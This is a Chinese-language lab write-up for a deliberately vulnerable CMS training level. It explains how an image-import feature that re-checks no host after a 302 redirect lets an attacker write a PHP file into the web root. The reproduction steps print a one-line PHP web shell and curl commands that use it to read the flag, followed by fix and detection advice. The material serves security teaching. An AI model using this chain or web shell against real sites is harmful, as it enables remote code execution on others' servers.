# 第 19 关 · Folio CMS 链接导入（单容器）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（WordPress 后台视觉语言） |
| 栈 | PHP 8.3.35 / Apache 2.4 / nginx |
| 容器 | `upload-labs-next/folio-19-single:1`（单容器：Apache 业务 + nginx 图库与入口） |
| 端口 | 宿主 `127.0.0.1:18019` → 容器 8000（nginx 统一入口） |
| 容器内端口 | nginx 8000（入口）、nginx 8080（图库 `folio-19-partner`）、Apache 80（业务 `folio-19-app`） |
| flag | `/flag`，由 `PALA_FLAG` / `LAB_FLAG` 注入 |
| 登录 | `author / folio2025`（Author 角色） |
| 目录 | `systems/folio-cms/levels/19-link-import-singleContainer/` |

## 2. 环境与启动

```bash
cd upload-labs-next/systems/folio-cms/levels/19-link-import-singleContainer
LAB_PORT=18019 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f docker/docker-compose.yaml up -d --build
curl -sS http://127.0.0.1:18019/healthz.php    # ok
bash checks/solve.sh
```

本单镜像变体把原 `folio-19-app` 与 `folio-19-partner` 两个服务合并进同一容器，构建上下文仍为 `systems/folio-cms`：

- `docker/nginx.conf` 两个 server：8080 提供图库（`cover.svg`、`seasonal-cover` 302），8000 为统一入口（`/partner/` 反向代理到 8080，其余代理到 127.0.0.1:80）。
- `docker/docker-entrypoint.sh` 写入 `/etc/hosts` 的 `folio-19-partner`、`folio-19-app` → 127.0.0.1，拉起 nginx 后执行原 `folio-entrypoint`（注入 flag、启动 Apache）。
- 业务源码复用 `../19-link-import/src/`，图库页面与入口配置在本变体的 `docker/` 下。

`docker/Dockerfile`（本变体）把 `/var/www/html/internal` 设为 `default-handler` 且 `php_admin_flag engine off`，让内部资源以源码形式返回，作为“外部图库可以返回任意字节”的观测点。

## 3. 业务链路

- `GET /login.php`：作者登录。
- `GET /index.php`：文章列表，显示标题、封面、作者、状态。
- `GET /import.php?article=1001`：导入封面表单。
- `POST /import.php`：提交 `article`、`url`；服务端取回内容，按最终 URL 的文件名保存到 `/uploads`，并更新文章封面。
- `GET /uploads/<name>`：封面文件。
- `GET /partner/`：图库预览（仅单容器变体提供的入口路径）。
- `GET /healthz.php`：健康检查。

正常业务下，作者粘贴 `http://folio-19-partner:8080/cover.svg`，服务端取回 SVG，保存为 `cover.svg`，文章列表出现封面。

## 4. 相关源码

`../19-link-import/src/import.php` 只校验初始 URL 的 host：

```php
function import_allowed(string $url): bool
{
    $p = parse_url($url);
    if (!is_array($p) || !in_array(strtolower((string)($p['scheme'] ?? '')), ['http', 'https'], true)) {
        return false;
    }
    return in_array(strtolower((string)($p['host'] ?? '')), PARTNER_HOSTS, true);
}
```

`import_fetch()` 手动跟随 3xx，但跟随后的 `$current` 不再经过 `import_allowed()`：

```php
if ($status >= 300 && $status < 400 && $location !== '') {
    $current = import_absolute($current, $location);
    continue;
}
```

落盘处用最终 URL 的 basename 作为文件名，直接写入 Web 根下的 `/uploads`，没有类型或扩展名检查：

```php
$name = basename($path);
$name = preg_replace('/[^A-Za-z0-9._-]/', '_', $name) ?? 'cover';
...
file_put_contents(UPLOAD_DIR . '/' . $name, $result['body']);
@chmod(UPLOAD_DIR . '/' . $name, 0644);
$articles[$index]['cover'] = '/uploads/' . $name;
```

## 5. 根因

一句话：**导入逻辑只对用户提交的第一个 URL 做图库 host 校验，跟随 302 后不再校验最终地址，也不校验响应类型；最终 URL 的 `cover.php` 被原样用作落盘文件名，文件写进可执行目录。**

三个条件：

1. `import_allowed()` 只检查初始 URL，`import_fetch()` 在 302 后直接请求 `Location`；
2. 落盘文件名取最终 URL 的 basename，没有白名单扩展名或服务端重命名；
3. `/uploads` 在 Web 根下，`.php` 由 Apache 交给 PHP 处理器。

合作图库的 `/seasonal-cover` 返回 `302 http://folio-19-app/internal/cover.php`；业务 Apache 取回该内部资源（源码形式），保存为 `/uploads/cover.php`，随后被当作 PHP 执行。

> **与真实来源的差异**：CVE-2025-12171 的公开记录是 WordPress 插件 `ingest_image()` 缺少类型校验，Author+ 可让服务端取回任意文件；原 CVE 的前提是攻击者可控制一个已配置的第三方服务器。本关在此基础上加入了「302 后不再校验 host」的实验室场景（LEVEL-SPECS 要求单独验证），并把“外部服务器返回任意字节”简化为容器内的 `/internal/cover.php` 源码端点。**不声称 302 白名单绕过是原 CVE 的原始行为**，也不声称这是真实 WordPress 插件的代码复现。

## 6. 复现步骤

### 6.1 登录并导入正常封面

```bash
COOKIE=/tmp/folio19.cookies
curl -sS -c "$COOKIE" -o /dev/null -w '%{redirect_url}\n' \
  -d 'username=author' -d 'password=folio2025' \
  http://127.0.0.1:18019/login.php
# http://127.0.0.1:18019/index.php

curl -sS -b "$COOKIE" -o /dev/null -w '%{redirect_url}\n' \
  -d 'article=1001' \
  -d 'url=http://folio-19-partner:8080/cover.svg' \
  http://127.0.0.1:18019/import.php
# http://127.0.0.1:18019/import.php?article=1001&imported=cover.svg
```

文章列表出现 `/uploads/cover.svg`，直接打开是 SVG。

### 6.2 反例

未登录：

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -d 'article=1001' -d 'url=http://folio-19-partner:8080/cover.svg' \
  http://127.0.0.1:18019/import.php
# http://127.0.0.1:18019/login.php?next=%2Fimport.php
```

非图库 host：

```bash
curl -sS -b "$COOKIE" -o /dev/null -w '%{redirect_url}\n' \
  -d 'article=1001' -d 'url=http://example.invalid/cover.svg' \
  http://127.0.0.1:18019/import.php
# http://127.0.0.1:18019/import.php?article=1001&error=host
```

图库不存在的资源：

```bash
curl -sS -b "$COOKIE" -o /dev/null -w '%{redirect_url}\n' \
  -d 'article=1001' -d 'url=http://folio-19-partner:8080/missing.svg' \
  http://127.0.0.1:18019/import.php
# ...error=fetch
```

### 6.3 通过 302 导入最终资源

```bash
curl -sS -b "$COOKIE" -o /dev/null -w '%{redirect_url}\n' \
  -d 'article=1001' \
  -d 'url=http://folio-19-partner:8080/seasonal-cover' \
  http://127.0.0.1:18019/import.php
# http://127.0.0.1:18019/import.php?article=1001&imported=cover.php
```

图库的 `seasonal-cover` 返回：

```http
HTTP/1.1 302 Found
Location: http://folio-19-app/internal/cover.php
```

业务 Apache 跟随到内部地址，取回：

```php
<?php echo shell_exec($_GET[0] ?? 'id'); ?>
```

并保存为 `/uploads/cover.php`。访问：

```bash
curl -sS 'http://127.0.0.1:18019/uploads/cover.php?0=cat%20/flag'
# <注入的 flag>
```

## 7. flag 获取与验证

实际输出：

```text
$ curl -sS 'http://127.0.0.1:18019/uploads/cover.php?0=cat%20/flag'
<注入的 flag>
```

测试同时覆盖图库预览、正常导入、未登录与非法 host、302 最终资源、无剧透与重置后的复测。

## 8. 修复建议

1. **每一跳都校验**：对 302 的 `Location` 重新执行 host/端口/协议白名单；限制跳转次数，禁止跳到私网、回环、链路本地地址。
2. **先解析 DNS 再连接**：校验解析后的 IP，防 DNS rebinding；不要把“初始 host 合法”当作整条链合法。
3. **类型校验**：检查 `Content-Type`、文件头 magic bytes，并只接受图片解码器能识别的格式；不要只信 URL 后缀。
4. **服务端重命名**：不要用远端 URL 的 basename 作为落盘名；生成随机文件名，扩展名由服务端按检测结果决定。
5. **存储与执行分离**：封面写入 Web 根之外，由只读的媒体服务按固定扩展名提供；上传目录禁止脚本执行。
6. **权限**：链接导入至少要求 Author+，但权限不是类型校验的替代；对第三方图库地址使用显式 allowlist，并定期审计。
7. 对应 WordPress 插件 CVE-2025-12171，升级到修复版本；无法升级时禁用该导入功能或限制为管理员。

## 9. 与真实来源的差异声明

| 项 | 本实现 | 真实 CVE / 产品 |
|---|---|---|
| 漏洞 | 初始 host 校验 + 302 后不校验 + 无类型校验 + 最终文件名落盘 | CVE-2025-12171：`ingest_image()` 缺类型校验 |
| 角色 | Author 登录后可导入 | 原 CVE 要求 Author+ |
| 第三方服务器 | 容器内的合作图库与 `/internal` 端点 | 原 CVE 要求攻击者控制已配置的第三方服务器 |
| 302 绕过 | 本关新增的实验室场景 | **不是**原 CVE 的公开描述 |
| 执行 | 写入 `/uploads` 后由 Apache/PHP 执行 | 原插件场景取决于站点配置与文件类型 |
| 部署形态 | 单容器内 Apache + nginx 双进程，保留原多服务关的全部业务链路 | 不声称复现真实 WordPress 部署 |
| 是否真实产品复现 | **否**，业务与代码均为虚构 | 不声称复现 WordPress 插件源码 |

## 10. 检测与防御视角

- 导入日志中同时记录初始 URL 与最终 URL；两者 host 不一致时告警。
- 关注 `Location` 指向 `127.0.0.1`、`169.254.0.0/16`、私有网段、容器服务名的请求。
- 监控 `/uploads` 下新增的 `.php`、`.phtml`、`.phar` 文件，以及 Content-Type 与扩展名不一致的封面。
- 媒体目录禁止脚本执行；封面服务只返回图片类型，不返回可执行内容。
